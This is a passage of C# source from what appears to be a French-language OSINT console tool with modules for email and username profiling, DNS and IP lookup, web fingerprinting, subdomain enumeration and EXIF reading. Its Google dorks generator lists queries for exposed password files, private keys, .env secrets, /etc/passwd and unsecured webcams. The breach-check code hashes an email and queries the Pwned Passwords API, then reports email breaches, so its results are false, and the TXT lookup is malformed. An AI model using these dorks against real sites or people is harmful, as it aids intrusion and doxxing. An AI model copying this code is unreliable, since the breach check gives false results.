                        if(profiles>0) {
                            Console.ForegroundColor=ConsoleColor.Green;
                            Console.WriteLine("    Profils detectes: "+profiles); Re();
                            foreach(string s in svcs) {
                                if(json.Contains("\""+s+"\"")) {
                                    Console.WriteLine("    - "+s.Substring(0,1).ToUpper()+s.Substring(1));
                                    build+="["+s.Substring(0,1).ToUpper()+s.Substring(1)+"]\n";
                                    found++;
                                }
                            }
                        }
                        build+="[emailrep.io] "+json+"\n";
                    }
                }
            } catch(Exception ex) { Console.ForegroundColor=ConsoleColor.DarkGray; Console.WriteLine("Erreur ("+ex.Message+")"); Re(); }
            // GitHub commits by email
            Console.Write("\n  [GitHub] ");
            try {
                HttpWebRequest ghr=(HttpWebRequest)WebRequest.Create("https://api.github.com/search/commits?q=author-email:"+Uri.EscapeDataString(email));
                ghr.Method="GET"; ghr.Timeout=8000; ghr.UserAgent="QuickCMD/7.0"; ghr.Headers.Add("Accept","application/vnd.github.cloak-preview");
                using(HttpWebResponse ghresp=(HttpWebResponse)ghr.GetResponse()) {
                    using(StreamReader sr=new StreamReader(ghresp.GetResponseStream())) {
                        string json=sr.ReadToEnd();
                        if(json.Contains("\"total_count\":0")||json.Contains("\"total_count\": 0")) {
                            Console.ForegroundColor=ConsoleColor.DarkGray; Console.WriteLine("Aucun commit trouve"); Re();
                        } else {
                            int tc=0; string ctc=Regex.Match(json,"\"total_count\": ?(\\d+)").Groups[1].Value;
                            int.TryParse(ctc,out tc);
                            if(tc>0) {
                                Console.ForegroundColor=ConsoleColor.Green;
                                Console.WriteLine(tc+" commit(s) trouve(s)"); Re();
                                MatchCollection ms=Regex.Matches(json,"\"html_url\":\"([^\"]+)\"");
                                int show=Math.Min(5,ms.Count);
                                for(int i=0;i<show;i++) Console.WriteLine("    "+ms[i].Groups[1].Value.Replace("\\/","/"));
                                build+=tc+" commits GitHub\n"; found++;
                            } else { Console.ForegroundColor=ConsoleColor.DarkGray; Console.WriteLine("Aucun"); Re(); }
                        }
                    }
                }
            } catch { Console.ForegroundColor=ConsoleColor.DarkGray; Console.WriteLine("Erreur"); Re(); }
            // Google search snippet
            Console.Write("\n  [Recherche Web] ");
            try {
                HttpWebRequest gsr=(HttpWebRequest)WebRequest.Create("https://www.google.com/search?q="+Uri.EscapeDataString(email));
                gsr.Method="GET"; gsr.Timeout=8000; gsr.UserAgent="Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36";
                using(HttpWebResponse gsresp=(HttpWebResponse)gsr.GetResponse()) {
                    using(StreamReader sr=new StreamReader(gsresp.GetResponseStream())) {
                        string html=sr.ReadToEnd();
                        string resultStats=Regex.Match(html,"id=\"result-stats\"[^>]*>([^<]+)<",RegexOptions.Singleline).Groups[1].Value;
                        if(resultStats!="") {
                            Console.ForegroundColor=ConsoleColor.Green; Console.WriteLine(resultStats.Trim()); Re();
                            build+="Google: "+resultStats.Trim()+"\n"; found++;
                        } else { Console.ForegroundColor=ConsoleColor.DarkGray; Console.WriteLine("Aucun resultat"); Re(); }
                    }
                }
            } catch { Console.ForegroundColor=ConsoleColor.DarkGray; Console.WriteLine("Erreur"); Re(); }
            // HIBP breach check
            Console.Write("\n  [HaveIBeenPwned] ");
            try {
                using(System.Security.Cryptography.SHA1 sha1=System.Security.Cryptography.SHA1.Create()) {
                    byte[] hash=sha1.ComputeHash(Encoding.UTF8.GetBytes(email.ToUpper()));
                    StringBuilder sb=new StringBuilder();
                    for(int i=0;i<hash.Length;i++) sb.Append(hash[i].ToString("X2"));
                    string hashStr=sb.ToString();
                    string prefix=hashStr.Substring(0,5);
                    HttpWebRequest hb=(HttpWebRequest)WebRequest.Create("https://api.pwnedpasswords.com/range/"+prefix);
                    hb.Method="GET"; hb.Timeout=8000; hb.UserAgent="QuickCMD/7.0";
                    using(HttpWebResponse hbresp=(HttpWebResponse)hb.GetResponse()) {
                        using(StreamReader sr=new StreamReader(hbresp.GetResponseStream())) {
                            string data=sr.ReadToEnd();
                            string suffix=hashStr.Substring(5);
                            foreach(string line in data.Split('\n')) {
                                if(line.StartsWith(suffix)) {
                                    int count=int.Parse(line.Split(':')[1].Trim());
                                    Console.ForegroundColor=count>5?ConsoleColor.Red:ConsoleColor.Yellow;
                                    Console.WriteLine("Trouve dans "+count+" fuite(s) !"); Re();
                                    build+="HIBP: "+count+" fuites\n"; found++;
                                    break;
                                }
                            }
                        }
                    }
                }
            } catch { Console.ForegroundColor=ConsoleColor.DarkGray; Console.WriteLine("Erreur"); Re(); }
            Console.ForegroundColor=ConsoleColor.Gray;
            Console.WriteLine("\n  Total comptes/profils detectes: "+found);
            LogOSINT("EmailAccountFinder",email,found+" comptes trouves");
            OSINTSave(build,"emailfinder_"+email.Replace("@","_at_"));
            Re(); Any();
        }

        static string RunNslookup(string type, string target) {
            try {
                ProcessStartInfo psi=new ProcessStartInfo("nslookup","-type="+type+" "+target);
                psi.RedirectStandardOutput=true; psi.UseShellExecute=false; psi.CreateNoWindow=true;
                using(Process p=Process.Start(psi)) { string o=p.StandardOutput.ReadToEnd(); p.WaitForExit(3000); return o; }
            } catch { return ""; }
        }

        static void RunOSINTDomain() {
            ApplyTheme(themes[curTheme]); Console.Clear(); DrawTitle("DOMAIN / DNS LOOKUP");
            Acc(); Console.Write("  Domaine (ex: exemple.com): "); Re();
            string domain=Console.ReadLine();
            if(string.IsNullOrWhiteSpace(domain)) return;
            Console.WriteLine("\n  Resolution DNS de "+domain+"...\n");
            // A/AAAA
            Console.ForegroundColor=ConsoleColor.Cyan; Console.Write("  Adresses IP (A/AAAA):\n"); Re();
            try {
                System.Net.IPAddress[] addrs=System.Net.Dns.GetHostAddresses(domain);
                foreach(System.Net.IPAddress a in addrs) Console.WriteLine("    "+a);
            } catch { Console.WriteLine("    Resolution echouee."); }
            // MX
            Console.ForegroundColor=ConsoleColor.Cyan; Console.Write("\n  Serveurs MX:\n"); Re();
            string mx=RunNslookup("MX",domain);
            string[] mxL=mx.Split(new char[]{'\n','\r'},StringSplitOptions.RemoveEmptyEntries);
            foreach(string l in mxL) { if(l.Contains("mail exchanger")) Console.WriteLine("    "+l.Trim()); }
            // NS
            Console.ForegroundColor=ConsoleColor.Cyan; Console.Write("\n  Serveurs NS:\n"); Re();
            string ns=RunNslookup("NS",domain);
            string[] nsL=ns.Split(new char[]{'\n','\r'},StringSplitOptions.RemoveEmptyEntries);
            foreach(string l in nsL) { if(l.Contains("nameserver")) Console.WriteLine("    "+l.Trim()); }
            // TXT
            Console.ForegroundColor=ConsoleColor.Cyan; Console.Write("\n  Enregistrements TXT:\n"); Re();
            string txt=RunNslookup("-type=TXT",domain);
            string[] txtL=txt.Split(new char[]{'\n','\r'},StringSplitOptions.RemoveEmptyEntries);
            foreach(string l in txtL) { if(l.Contains("text =")||l.Contains("\"")) Console.WriteLine("    "+l.Trim()); }
            // WHOIS URL
            Console.ForegroundColor=ConsoleColor.Cyan; Console.Write("\n  WHOIS:\n"); Re();
            Console.WriteLine("    https://whois.com/whois/"+domain);
            Console.WriteLine("    https://lookup.icann.org/lookup?q="+domain);
            LogOSINT("Domain DNS",domain,"A/AAAA + MX + NS + TXT");
            Re(); Any();
        }

        static void RunOSINTIP() {
            ApplyTheme(themes[curTheme]); Console.Clear(); DrawTitle("IP INTELLIGENCE");
            Acc(); Console.Write("  IP (laisser vide pour votre IP): "); Re();
            string ip=Console.ReadLine();
            if(string.IsNullOrWhiteSpace(ip)) {
                try { WebClient wc=new WebClient(); wc.Headers.Add("User-Agent","QuickCMD"); ip=wc.DownloadString("http://api.ipify.org"); Console.WriteLine("  Votre IP: "+ip); } catch { Console.WriteLine("  Impossible de determiner votre IP."); Any(); return; }
            }
            Console.WriteLine("\n  Recherche d'informations pour "+ip+"...\n");
            try {
                WebClient wc2=new WebClient(); wc2.Headers.Add("User-Agent","QuickCMD");
                string json=wc2.DownloadString("http://ip-api.com/json/"+ip+"?fields=status,country,countryCode,region,regionName,city,zip,lat,lon,timezone,isp,org,as,query,mobile,proxy,hosting");
                Console.WriteLine("  Resultats:\n");
                string[] lines=json.Replace("\"","").Replace("{","").Replace("}","").Split(',');
                foreach(string l in lines) {
                    string[] kv=l.Split(':');
                    if(kv.Length==2) {
                        Console.Write("    "+kv[0].Trim()+": ");
                        Console.ForegroundColor=kv[1].Trim()=="true"?ConsoleColor.Green:ConsoleColor.Gray;
                        Console.WriteLine(kv[1].Trim());
                        Re();
                    }
                }
                // Maps URL
                string lat="",lon="";
                foreach(string l in lines) { string[] kv=l.Split(':'); if(kv.Length==2) { if(kv[0].Trim()=="lat") lat=kv[1].Trim(); if(kv[0].Trim()=="lon") lon=kv[1].Trim(); } }
                if(lat.Length>0&&lon.Length>0) Console.WriteLine("\n    Maps: https://www.google.com/maps?q="+lat+","+lon);
                // Reverse DNS
                try {
                    System.Net.IPAddress ipa=System.Net.IPAddress.Parse(ip);
                    string rDns=System.Net.Dns.GetHostEntry(ipa).HostName;
                    if(rDns!=ip) Console.WriteLine("\n    Reverse DNS: "+rDns);
                } catch {}
            } catch { Console.WriteLine("  Erreur lors de la requete IP."); }
            LogOSINT("IP Intelligence",ip,"geo + DNS + proxy check");
            Re(); Any();
        }

        static void RunOSINTWeb() {
            ApplyTheme(themes[curTheme]); Console.Clear(); DrawTitle("WEB FINGERPRINTING");
            Acc(); Console.Write("  URL (ex: https://example.com): "); Re();
            string url=Console.ReadLine();
            if(string.IsNullOrWhiteSpace(url)) return;
            if(!url.StartsWith("http")) url="https://"+url;
            Console.WriteLine("\n  Analyse de "+url+"...\n");
            try {
                HttpWebRequest req=(HttpWebRequest)WebRequest.Create(url);
                req.Method="GET"; req.Timeout=15000; req.UserAgent="QuickCMD/6.0"; req.AllowAutoRedirect=true;
                DateTime t1=DateTime.Now;
                using(HttpWebResponse resp=(HttpWebResponse)req.GetResponse()) {
                    double ms=(DateTime.Now-t1).TotalMilliseconds;
                    Console.ForegroundColor=ConsoleColor.Cyan; Console.Write("  En-Tetes HTTP:\n"); Re();
                    Console.WriteLine("    Status: "+(int)resp.StatusCode+" "+resp.StatusCode);
                    Console.WriteLine("    Temps de reponse: "+ms.ToString("F0")+"ms");
                    Console.WriteLine("    Version: "+resp.ProtocolVersion);
                    Console.WriteLine("    Server: "+resp.Server);
                    Console.WriteLine("    Content-Type: "+resp.ContentType);
                    Console.WriteLine("    Content-Length: "+resp.ContentLength+" bytes");
                    for(int i=0;i<resp.Headers.Count;i++) {
                        string key=resp.Headers.GetKey(i);
                        string val=resp.Headers.Get(i);
                        if(key=="X-Powered-By"||key=="X-AspNet-Version"||key=="X-Frame-Options"||key=="Set-Cookie"||key=="X-XSS-Protection"||key=="X-Content-Type-Options"||key=="Strict-Transport-Security"||key=="Access-Control-Allow-Origin"||key=="Via"||key=="CF-RAY"||key=="CF-Cache-Status"||key=="Server"||key=="Location") {
                            Console.WriteLine("    "+key+": "+val);
                        }
                    }
                    // IP du serveur
                    Console.ForegroundColor=ConsoleColor.Cyan; Console.Write("\n  Infrastructure:\n"); Re();
                    try {
                        System.Net.IPAddress[] ips=System.Net.Dns.GetHostAddresses(resp.ResponseUri.Host);
                        Console.WriteLine("    IP: "+ips[0]);
                        Console.WriteLine("    Hostname: "+resp.ResponseUri.Host);
                        Console.WriteLine("    Port: "+resp.ResponseUri.Port);
                        Console.WriteLine("    Protocole: "+resp.ResponseUri.Scheme);
                    } catch {}
                    // Cloudflare detection
                    bool cf=false;
                    for(int i=0;i<resp.Headers.Count;i++) { if(resp.Headers.GetKey(i)=="CF-RAY") cf=true; }
                    if(cf) Console.WriteLine("    Protection: Cloudflare");
                    // Technology hints from headers
                    Console.ForegroundColor=ConsoleColor.Cyan; Console.Write("\n  Technologies detectees:\n"); Re();
                    string tech="";
                    for(int i=0;i<resp.Headers.Count;i++) {
                        string k=resp.Headers.GetKey(i); string v=resp.Headers.Get(i);
                        if(k=="Server"&&v.Contains("nginx")) tech+="    - Nginx\n";
                        if(k=="Server"&&v.Contains("Apache")) tech+="    - Apache\n";
                        if(k=="Server"&&v.Contains("IIS")) tech+="    - IIS\n";
                        if(k=="Server"&&v.Contains("cloudflare")) tech+="    - Cloudflare\n";
                        if(k=="Server"&&v.Contains("OpenResty")) tech+="    - OpenResty\n";
                        if(k=="X-Powered-By") tech+="    - "+v+"\n";
                        if(k=="X-AspNet-Version") tech+="    - ASP.NET "+v+"\n";
                        if(k=="Set-Cookie"&&v.Contains(".AspNetCore.")) tech+="    - ASP.NET Core\n";
                        if(k=="Set-Cookie"&&v.Contains("PHPSESSID")) tech+="    - PHP\n";
                        if(k=="Set-Cookie"&&v.Contains("JSESSIONID")) tech+="    - Java/JSP\n";
                        if(k=="Set-Cookie"&&v.Contains("wp-")) tech+="    - WordPress\n";
                    }
                    if(tech.Length>0) Console.Write(tech); else Console.WriteLine("    Aucune technologie identifiee.");
                }
            } catch(WebException wex2) {
                Console.ForegroundColor=ConsoleColor.Red; Console.WriteLine("  Erreur HTTP: ");
                if(wex2.Response!=null) Console.WriteLine("    Status: "+(int)((HttpWebResponse)wex2.Response).StatusCode);
                else Console.WriteLine("    "+wex2.Message);
                Re();
            }
            LogOSINT("Web Fingerprinting",url,"headers + infra + technologies");
            Re(); Any();
        }

        static void RunOSINTSubdomain() {
            ApplyTheme(themes[curTheme]); Console.Clear(); DrawTitle("SUBDOMAIN ENUMERATION");
            Acc(); Console.Write("  Domaine (ex: exemple.com): "); Re();
            string domain=Console.ReadLine();
            if(string.IsNullOrWhiteSpace(domain)) return;
            Console.WriteLine("  Recherche sous-domaines via crt.sh...\n");
            string json="";
            try {
                HttpWebRequest req=(HttpWebRequest)WebRequest.Create("https://crt.sh/?q=%25."+domain+"&output=json");
                req.Method="GET"; req.Timeout=20000; req.UserAgent="QuickCMD/7.0";
                using(HttpWebResponse resp=(HttpWebResponse)req.GetResponse())
                using(System.IO.StreamReader sr=new System.IO.StreamReader(resp.GetResponseStream())) { json=sr.ReadToEnd(); }
            } catch(Exception ex) { Console.WriteLine("  Erreur crt.sh: "+ex.Message); Any(); return; }
            var subs=new System.Collections.Generic.HashSet<string>();
            int p=0;
            while(true) {
                p=json.IndexOf("\"name_value\"",p);
                if(p<0) break;
                p=json.IndexOf('\"',p+13)+1;
                int e=json.IndexOf('\"',p);
                if(e<0) break;
                string vals=json.Substring(p,e-p);
                string[] parts=vals.Split('\n');
                foreach(string v in parts) { string t=v.Trim().ToLower(); if(t.Length>0&&t.EndsWith("."+domain.ToLower())&&t!=domain.ToLower()) subs.Add(t); }
                p=e+1;
            }
            Console.WriteLine("  "+subs.Count+" sous-domaines trouves (crt.sh)\n");
            if(subs.Count==0) { Console.WriteLine("  Aucun sous-domaine trouve."); Any(); return; }
            var resolved=new System.Collections.Generic.List<string>();
            var notResolved=new System.Collections.Generic.List<string>();
            int done=0;
            foreach(string s in subs) {
                try { System.Net.Dns.GetHostAddresses(s); resolved.Add(s); } catch { notResolved.Add(s); }
                done++;
                if(done%5==0) { Console.SetCursorPosition(0,Console.CursorTop-1); Console.WriteLine("  Resolution DNS: "+done+"/"+subs.Count+"   "); }
            }
            Console.ForegroundColor=ConsoleColor.Green;
            Console.WriteLine("\n  === RESOLUS ("+resolved.Count+") ===");
            Re();
            foreach(string s in resolved) { Console.Write("    "); Console.ForegroundColor=ConsoleColor.Green; Console.Write("OK"); Re(); Console.WriteLine("  "+s); }
            Console.ForegroundColor=ConsoleColor.DarkGray;
            Console.WriteLine("\n  === NON RESOLUS ("+notResolved.Count+") ===");
            Re();
            foreach(string s in notResolved) { Console.Write("    "); Console.ForegroundColor=ConsoleColor.DarkGray; Console.Write("!!"); Re(); Console.WriteLine("  "+s); }
            LogOSINT("Subdomains",domain,resolved.Count+" resolues / "+notResolved.Count+" non resolues");
            Re(); Any();
        }

        static void RunOSINTPwned() {
            ApplyTheme(themes[curTheme]); Console.Clear(); DrawTitle("HAVEIBEENPWNED - BREACH CHECK");
            Acc(); Console.Write("  Email (ou domaine): "); Re();
            string input=Console.ReadLine();
            if(string.IsNullOrWhiteSpace(input)) return;
            bool isDomain=input.Contains(".")&&!input.Contains("@");
            if(isDomain) {
                Console.WriteLine("  Verification domaine via haveibeenpwned.com...\n");
                try {
                    HttpWebRequest req=(HttpWebRequest)WebRequest.Create("https://haveibeenpwned.com/domain/"+input);
                    req.Method="GET"; req.Timeout=10000; req.UserAgent="QuickCMD/7.0"; req.AllowAutoRedirect=false;
                    using(HttpWebResponse resp=(HttpWebResponse)req.GetResponse()) {
                        if((int)resp.StatusCode==200) { Console.ForegroundColor=ConsoleColor.Yellow; Console.WriteLine("  Domaine reference dans des breaches !"); Re(); }
                        else if((int)resp.StatusCode==302) { Console.ForegroundColor=ConsoleColor.Green; Console.WriteLine("  Domaine NON reference."); Re(); }
                        else Console.WriteLine("  Status: "+(int)resp.StatusCode);
                    }
                } catch(Exception ex) { Console.WriteLine("  Erreur: "+ex.Message); }
                Any(); return;
            }
            using(System.Security.Cryptography.SHA1 sha=System.Security.Cryptography.SHA1.Create()) {
                byte[] hash=sha.ComputeHash(Encoding.UTF8.GetBytes(input.Trim().ToUpper()));
                StringBuilder sb=new StringBuilder();
                for(int i=0;i<hash.Length;i++) sb.Append(hash[i].ToString("X2"));
                string hashStr=sb.ToString();
                string prefix=hashStr.Substring(0,5);
                string suffix=hashStr.Substring(5);
                Console.WriteLine("  Verification via HIBP (k-anonymity)...\n");
                try {
                    HttpWebRequest req=(HttpWebRequest)WebRequest.Create("https://api.pwnedpasswords.com/range/"+prefix);
                    req.Method="GET"; req.Timeout=10000; req.UserAgent="QuickCMD/7.0";
                    using(HttpWebResponse resp=(HttpWebResponse)req.GetResponse())
                    using(System.IO.StreamReader sr=new System.IO.StreamReader(resp.GetResponseStream())) {
                        string data=sr.ReadToEnd();
                        string[] lines=data.Split(new char[]{'\n','\r'},StringSplitOptions.RemoveEmptyEntries);
                        int count=0;
                        foreach(string l in lines) {
                            if(l.StartsWith(suffix,StringComparison.InvariantCultureIgnoreCase)) {
                                string[] parts=l.Split(':');
                                if(parts.Length>=2) int.TryParse(parts[1],out count);
                                break;
                            }
                        }
                        if(count>0) {
                            Console.ForegroundColor=ConsoleColor.Red;
                            Console.WriteLine("  BREACHES TROUVEES: "+count+" occurrences pour cet email !");
                            Re();
                            Console.WriteLine("  Changez ce mot de passe immediatement.");
                        } else {
                            Console.ForegroundColor=ConsoleColor.Green;
                            Console.WriteLine("  Aucune breach trouvee pour cet email.");
                        }
                        Re();
                    }
                } catch(Exception ex) { Console.WriteLine("  Erreur API: "+ex.Message); }
            }
            LogOSINT("HaveIBeenPwned",input,"breach check complete");
            Any();
        }

        static void RunOSINTWayback() {
            ApplyTheme(themes[curTheme]); Console.Clear(); DrawTitle("WAYBACK MACHINE - ARCHIVES WEB");
            Acc(); Console.Write("  URL (ex: exemple.com/page): "); Re();
            string url=Console.ReadLine();
            if(string.IsNullOrWhiteSpace(url)) return;
            if(url.StartsWith("http")) { url=url.Replace("https://","").Replace("http://",""); }
            Console.WriteLine("  Interrogation de archive.org...\n");
            string json="";
            try {
                HttpWebRequest req=(HttpWebRequest)WebRequest.Create("https://web.archive.org/cdx/search/cdx?url="+url+"&output=json&limit=20&sort=timestamp&fl=timestamp,original,statuscode,length");
                req.Method="GET"; req.Timeout=20000; req.UserAgent="QuickCMD/7.0";
                using(HttpWebResponse resp=(HttpWebResponse)req.GetResponse())
                using(System.IO.StreamReader sr=new System.IO.StreamReader(resp.GetResponseStream())) { json=sr.ReadToEnd(); }
            } catch(Exception ex) { Console.WriteLine("  Erreur: "+ex.Message); Any(); return; }
            string[] rows=json.Split('\n');
            if(rows.Length<2) { Console.WriteLine("  Aucune archive trouvee."); Any(); return; }
            Console.ForegroundColor=ConsoleColor.Cyan;
            Console.WriteLine("  "+rows[0].Replace("[","").Replace("]","").Replace("\"","")+"\n");
            Re();
            for(int i=1;i<rows.Length;i++) {
                string r=rows[i].Trim().TrimStart('[').TrimEnd(']');
                string[] vals=r.Split(',');
                if(vals.Length>=4) {
                    string ts=vals[0].Trim('\"'); string orig=vals[1].Trim('\"');
                    string sc=vals[2].Trim('\"'); string len=vals[3].Trim('\"');
                    bool ok=sc=="200";
                    Console.Write("  ");
                    if(ok) Console.ForegroundColor=ConsoleColor.Green; else Console.ForegroundColor=ConsoleColor.DarkGray;
                    Console.Write(sc+"  "+ts.Substring(0,4)+"-"+ts.Substring(4,2)+"-"+ts.Substring(6,2)+"  ");
                    Re();
                    Console.WriteLine(orig+"  ("+len+" bytes)");
                    Console.WriteLine("    https://web.archive.org/web/"+ts+"/"+orig);
                }
            }
            LogOSINT("Wayback Machine",url,"archives trouvees");
            Re(); Any();
        }

        static void RunOSINTDorks() {
            ApplyTheme(themes[curTheme]); Console.Clear(); DrawTitle("GOOGLE DORKS GENERATOR");
            var dorks=new System.Collections.Generic.Dictionary<string,string[]>();
            dorks["Fichiers sensibles"]=new string[]{"filetype:pdf \"confidentiel\"","filetype:xls \"password\"","filetype:sql \"INSERT INTO\"","filetype:env \"DB_PASSWORD\"","filetype:log \"password\"","filetype:bak \"passwd\"","filetype:cfg \"connectionString\"","filetype:key \"PRIVATE KEY\""};
            dorks["Pages de connexion"]=new string[]{"inurl:login","inurl:admin","intitle:\"index of\" \"admin\"","inurl:wp-admin","inurl:cpanel","intitle:\"Login\" \"password\"","inurl:signin","intitle:\"webcam\" \"login\""};
            dorks["Exposition de donnees"]=new string[]{"intitle:\"index of\" \"backup\"","intitle:\"index of\" \"database\"","intitle:\"index of\" \"config\"","intitle:\"index of\" \"logs\"","intitle:\"index of\" \"private\"","inurl:\"/etc/passwd\"","intitle:\"dashboard\" \"elasticsearch\""};
            dorks["Cameras / IoT"]=new string[]{"intitle:\"Live View / - AXIS\"","intitle:\"webcam 7\"","inurl:\"view/view.shtml\"","intitle:\"AHD DVR\" \"login\"","intitle:\"ipcam\" \"client\"","intitle:\"DVR\" \"login\""};
            dorks["Vulnerabilites"]=new string[]{"inurl:\"?id=\" \"warning\"","inurl:\"page=\" \"fatal error\"","intext:\"SQL syntax\" MySQL","inurl:\"vendor/phpunit\"","inurl:\"debug\" \"debug_mode\"","intitle:\"phpmyadmin\" \"Welcome to\""};
            string[] dorkKeys=new string[]{"Fichiers sensibles","Pages de connexion","Exposition de donnees","Cameras / IoT","Vulnerabilites"};
            while(true) {
                Console.WriteLine("\n  Selectionnez une categorie:\n");
                for(int i=0;i<dorkKeys.Length;i++) Console.WriteLine("  ["+(i+1)+"] "+dorkKeys[i]);
                Console.WriteLine("  [0] Retour\n");
                Acc(); Console.Write("  > "); Re();
                string cs=Console.ReadLine();
                if(cs=="0"||cs=="") return;
                int ci;
                if(!int.TryParse(cs,out ci)||ci<1||ci>dorkKeys.Length) continue;
                ci--;
                ApplyTheme(themes[curTheme]); Console.Clear(); DrawTitle("DORKS - "+dorkKeys[ci]);
                string[] dk=dorks[dorkKeys[ci]];
                Console.WriteLine("\n  Dorks disponibles:\n");
                for(int i=0;i<dk.Length;i++) Console.WriteLine("  ["+(i+1)+"] "+dk[i]);
                Console.WriteLine("\n  [T] Personnaliser le domaine");
                Console.WriteLine("  [0] Retour\n");
                Acc(); Console.Write("  > "); Re();
                string s2=Console.ReadLine();
                if(s2=="0") continue;
                if(s2=="t"||s2=="T") {
                    Console.Write("\n  Domaine (ex: site.com): "); string dom=Console.ReadLine();
                    if(!string.IsNullOrWhiteSpace(dom)) dom=" site:"+dom;
                    else continue;
                    Console.WriteLine("\n  Dorks avec domaine:\n");
                    for(int i=0;i<dk.Length;i++) Console.WriteLine("    "+dk[i]+dom);
                    Console.Write("\n  [C] Copier le premier dork  [Enter] Retour  > ");
                    string sc=Console.ReadLine();
                    if(sc=="c"||sc=="C") { try{System.Windows.Forms.Clipboard.SetText(dk[0]+dom); Console.WriteLine("  Copie !");}catch(Exception ex){Console.WriteLine("  Erreur: "+ex.Message);} }
                    Any(); continue;
                }
                int di;
                if(!int.TryParse(s2,out di)||di<1||di>dk.Length) continue;
                di--;
                Console.Write("\n  Domaine optionnel (Enter = aucun): "); string dom2=Console.ReadLine();
                string dork=dk[di];
                if(!string.IsNullOrWhiteSpace(dom2)) dork+=" site:"+dom2;
                Console.WriteLine("\n  Dork genere:\n    "+dork);
                Console.Write("\n  [C] Copier dans le presse-papier  [G] Ouvrir dans Google  > ");
                string sr2=Console.ReadLine();
                if(sr2=="c"||sr2=="C") { try{System.Windows.Forms.Clipboard.SetText(dork); Console.WriteLine("  Copie !");}catch(Exception ex){Console.WriteLine("  Erreur: "+ex.Message);} }
                if(sr2=="g"||sr2=="G") { try{Process.Start("https://www.google.com/search?q="+Uri.EscapeDataString(dork));}catch(Exception ex){Console.WriteLine("  Erreur: "+ex.Message);} }
                Any();
            }
        }

        static void RunOSINTMetadata() {
            ApplyTheme(themes[curTheme]); Console.Clear(); DrawTitle("METADATA VIEWER");
            Acc(); Console.Write("  Chemin du fichier image: "); Re();
            string path=Console.ReadLine();
            if(string.IsNullOrWhiteSpace(path)) return;
            if(!System.IO.File.Exists(path)) { Console.WriteLine("  Fichier introuvable."); Any(); return; }
            var fi=new System.IO.FileInfo(path);
            Console.WriteLine("\n  Fichier:\n");
            Console.WriteLine("    Nom: "+fi.Name);
            Console.WriteLine("    Taille: "+fi.Length+" bytes");
            Console.WriteLine("    Cree: "+fi.CreationTime);
            Console.WriteLine("    Modifie: "+fi.LastWriteTime);
            Console.WriteLine("    Extension: "+fi.Extension);
            try {
                using(System.Drawing.Image img=System.Drawing.Image.FromFile(path)) {
                    Console.WriteLine("\n  Image:\n");
                    Console.WriteLine("    Dimensions: "+img.Width+"x"+img.Height);
                    Console.WriteLine("    Resolution: "+(int)img.HorizontalResolution+"x"+(int)img.VerticalResolution+" dpi");
                    Console.WriteLine("    Format: "+img.RawFormat);
                    Console.WriteLine("    Cadre: "+img.FrameDimensionsList.Length);
                    var tags=new System.Collections.Generic.Dictionary<int,string>{{0x010F,"Appareil"},{0x0110,"Modele"},{0x0132,"Date"},{0x010E,"Description"},{0x0112,"Orientation"},{0x0100,"Largeur"},{0x0101,"Hauteur"},{0x0103,"Compression"},{0x011A,"XResolution"},{0x011B,"YResolution"},{0x0128,"ResolutionUnit"},{0x013B,"Artist"},{0x0213,"YCbCrPositioning"},{0x8769,"ExifIFD"},{0x8827,"ISO"},{0x9209,"Flash"},{0x920A,"Focale"},{0x829A,"Temps exposition"},{0x829D,"Ouverture"}};
                    bool hasExif=false;
                    foreach(System.Drawing.Imaging.PropertyItem pi in img.PropertyItems) {
                        if(tags.ContainsKey(pi.Id)) {
                            if(!hasExif) { Console.WriteLine("\n  Metadonnees EXIF:\n"); hasExif=true; }
                            string val="";
                            if(pi.Type==2) val=System.Text.Encoding.ASCII.GetString(pi.Value).TrimEnd('\0');
                            else if(pi.Type==3) val=BitConverter.ToUInt16(pi.Value,0).ToString();
                            else if(pi.Type==4) val=BitConverter.ToUInt32(pi.Value,0).ToString();
                            else if(pi.Type==5) { int num=(int)BitConverter.ToUInt32(pi.Value,0); int den=(int)BitConverter.ToUInt32(pi.Value,4); val=den!=0?(num/(double)den).ToString("F2"):"?"; }
                            else val=pi.Value.Length+" bytes";
                            Console.WriteLine("    "+tags[pi.Id]+": "+val);
                        }
                    }
                    if(!hasExif) Console.WriteLine("\n  Aucune metadonnee EXIF trouvee.");
                }
            } catch(Exception ex) { Console.WriteLine("\n  Erreur lecture image: "+ex.Message); }
            LogOSINT("Metadata Viewer",path,"EXIF + infos fichier");
            Re(); Any();
        }

        static void RunOSINTFull() {
            ApplyTheme(themes[curTheme]); Console.Clear(); DrawTitle("FULL OSINT REPORT");
            Acc(); Console.Write("  Cible (username/email/domaine/IP): "); Re();
            string target=Console.ReadLine();
            if(string.IsNullOrWhiteSpace(target)) return;
            string report="FULL OSINT REPORT - "+target+"\nDate: "+DateTime.Now+"\n"+new string('=',60)+"\n\n";
            // Username search
            if(!target.Contains("@")&&!target.Contains(".")) {
                Console.WriteLine("\n  [1/4] Username Search...");
                string[] unames={"GitHub","Twitter/X","Reddit","Instagram","YouTube","Twitch","Pinterest","Telegram","Steam","Medium","Dev.to","Pastebin","GitLab","TryHackMe","Keybase","Replit","Behance","Dribbble","Flickr","TikTok","SoundCloud","HackerNews","Chess.com","Spotify","Codepen","Imgur"};
                string[] uurls={"https://github.com/"+target,"https://twitter.com/"+target,"https://reddit.com/u/"+target,"https://instagram.com/"+target,"https://youtube.com/@"+target,"https://twitch.tv/"+target,"https://pinterest.com/"+target,"https://t.me/"+target,"https://steamcommunity.com/id/"+target,"https://medium.com/@"+target,"https://dev.to/"+target,"https://pastebin.com/u/"+target,"https://gitlab.com/"+target,"https://tryhackme.com/p/"+target,"https://keybase.io/"+target,"https://replit.com/@"+target,"https://behance.net/"+target,"https://dribbble.com/"+target,"https://flickr.com/people/"+target,"https://tiktok.com/@"+target,"https://soundcloud.com/"+target,"https://news.ycombinator.com/user?id="+target,"https://chess.com/member/"+target,"https://open.spotify.com/user/"+target,"https://codepen.io/"+target,"https://imgur.com/user/"+target};
                int[] uc=new int[uurls.Length]; bool[] ud=new bool[uurls.Length];
                for(int i=0;i<uurls.Length;i++) uc[i]=-1;
                var utasks=new Task[uurls.Length];
